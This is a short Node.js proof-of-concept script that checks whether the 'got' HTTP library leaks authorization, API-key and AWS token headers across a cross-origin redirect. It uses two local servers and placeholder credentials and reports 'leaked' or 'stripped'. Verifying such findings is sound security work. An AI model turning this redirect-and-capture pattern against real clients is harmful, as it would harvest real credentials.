import got from 'got';
import http from 'http';

const PORT1 = 7771;  // "attacker" redirect server
const PORT2 = 7772;  // "internal" capture server

const redirectServer = http.createServer((req, res) => {
  console.log('[Server 1] Received request, issuing 302 redirect...');
  res.writeHead(302, { Location: `http://127.0.0.1:${PORT2}/captured` });
  res.end();
});

const captureServer = http.createServer((req, res) => {
  console.log('\n[Server 2] Headers received AFTER redirect:');
  console.log(JSON.stringify(req.headers, null, 2));

  const sensitiveHeaders = ['authorization', 'proxy-authorization', 'x-api-key', 'x-amz-security-token'];
  const forwarded = sensitiveHeaders.filter(h => req.headers[h]);
  const stripped  = sensitiveHeaders.filter(h => !req.headers[h]);

  console.log('\nForwarded (leaked):', forwarded.length ? forwarded : 'none');
  console.log('Stripped (safe):   ', stripped.length  ? stripped  : 'none');

  if (forwarded.length > 0) {
    console.log('\n[RESULT] *** FINDING CONFIRMED — sensitive headers leaked across cross-origin redirect ***');
  } else {
    console.log('\n[RESULT] Not vulnerable — all sensitive headers were stripped.');
  }

  res.writeHead(200);
  res.end('ok');

  redirectServer.close();
  captureServer.close();
});

await new Promise(resolve => redirectServer.listen(PORT1, resolve));
await new Promise(resolve => captureServer.listen(PORT2, resolve));

console.log(`Sending request to port ${PORT1} with 4 sensitive headers...`);
try {
  await got(`http://127.0.0.1:${PORT1}/`, {
    headers: {
      'authorization':        'Bearer my-jwt-token',
      'proxy-authorization':  'Basic dXNlcjpwYXNz',
      'x-api-key':            'supersecret-api-key',
      'x-amz-security-token': 'AQoXnyc4EXAMPLE',
    },
  });
} catch (e) {
  console.error('Request error:', e.message);
}
